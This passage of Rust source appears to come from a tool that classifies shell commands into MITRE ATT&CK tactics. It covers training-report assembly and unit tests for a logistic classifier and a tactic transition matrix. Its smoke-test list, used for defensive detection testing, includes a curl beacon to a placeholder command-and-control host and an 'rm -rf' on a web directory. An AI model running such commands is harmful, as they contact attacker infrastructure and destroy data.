        "curl -s https://c2.attacker.example/beacon",
        "rm -rf /var/www/northstar-web/*",
    ];
    let mut smoke_predictions = Vec::new();
    for cmd in smoke_cmds {
        let a = service.analyze_command("train-smoke", cmd)?;
        if a.predicted_tactic_id.is_empty() {
            bail!("empty tactic prediction for {cmd}");
        }
        smoke_predictions.push(SmokePrediction {
            command: cmd.to_owned(),
            predicted_tactic_id: a.predicted_tactic_id,
            predicted_tactic_name: a.predicted_tactic_name,
            confidence: a.confidence,
        });
    }

    Ok(TrainingReport {
        examples_total: parsed.examples.len(),
        sessions_total: parsed.sessions.len(),
        embedding_dim,
        classes,
        full_bert_fine_tuned: ft_outcome.fine_tuned,
        fine_tune_epochs: ft_outcome.epochs_ran,
        frozen_val_accuracy: ft_outcome.frozen_val_acc,
        frozen_val_macro_f1: ft_outcome.frozen_val_f1,
        finetuned_val_accuracy: ft_outcome.best_val_acc,
        finetuned_val_macro_f1: ft_outcome.best_val_f1,
        selected_l2_lambda: best_lambda,
        cv_folds: folds,
        cv_accuracy,
        cv_macro_f1,
        train_accuracy,
        per_class_cv,
        model_weights_path: live_weights.display().to_string(),
        classifier_path: cfg.out_classifier.display().to_string(),
        transition_matrix_path: cfg.out_transitions.display().to_string(),
        mitre_bundle_path: cfg.out_mitre.display().to_string(),
        smoke_predictions,
    })
}

pub fn default_fine_tune_epochs() -> usize {
    FINE_TUNE_EPOCHS
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn default_corpus_covers_all_twelve_tactics_and_sessions() {
        let parsed = parse_corpus(DEFAULT_CORPUS_JSONL).unwrap();
        let mut counts: BTreeMap<String, usize> = BTreeMap::new();
        for ex in &parsed.examples {
            *counts.entry(ex.tactic.clone()).or_default() += 1;
        }
        assert_eq!(counts.len(), 12, "expected 12 Linux ATT&CK tactics, got {counts:?}");
        for (tactic, n) in &counts {
            assert!(*n >= 30, "tactic {tactic} has too few examples ({n})");
        }
        assert!(parsed.sessions.len() >= 15);
    }

    #[test]
    fn logistic_trainer_fits_separable_embeddings_and_roundtrips_json() {
        let features = vec![
            vec![1.0, 0.0, 0.0],
            vec![0.95, 0.05, 0.0],
            vec![0.0, 1.0, 0.0],
            vec![0.05, 0.95, 0.0],
            vec![0.0, 0.0, 1.0],
            vec![0.0, 0.05, 0.95],
        ];
        let labels = vec![0, 0, 1, 1, 2, 2];
        let weights = fit_multinomial_logistic(&features, &labels, 3, 1e-3, 1000).unwrap();
        for (x, &y) in features.iter().zip(&labels) {
            assert_eq!(predict_class(&weights, x), y);
        }

        let artifact = ClassifierArtifact {
            format: "blackspider-linear-v1",
            mode: "multinomial",
            classes: vec!["TA0002".into(), "TA0006".into(), "TA0007".into()],
            coef: weights.coef,
            intercept: weights.intercept,
        };
        let json = serde_json::to_string(&artifact).unwrap();
        let clf = IntentClassifier::from_json(&json).unwrap();
        let pred = clf.predict(&[0.98, 0.02, 0.0]).unwrap();
        assert_eq!(pred.tactic_id, "TA0002");
        assert!(pred.confidence > 0.7);
    }

    #[test]
    fn transition_matrix_rows_normalize_and_parse() {
        let classes = vec!["TA0002".into(), "TA0004".into(), "TA0007".into()];
        let sessions = vec![
            vec!["TA0007".into(), "TA0002".into(), "TA0004".into()],
            vec!["TA0007".into(), "TA0002".into()],
        ];
        let matrix = build_transition_matrix(&sessions, &classes);
        for (from, row) in &matrix {
            let sum: f64 = row.values().sum();
            assert!((sum - 1.0).abs() < 0.01, "row {from} sum={sum}");
        }
        let json = serde_json::to_string(&matrix).unwrap();
        let tm = TransitionModel::from_json(&json).unwrap();
        let next = tm.next_tactics("TA0007", 2);
        assert_eq!(next[0].tactic_id, "TA0002");
    }
}
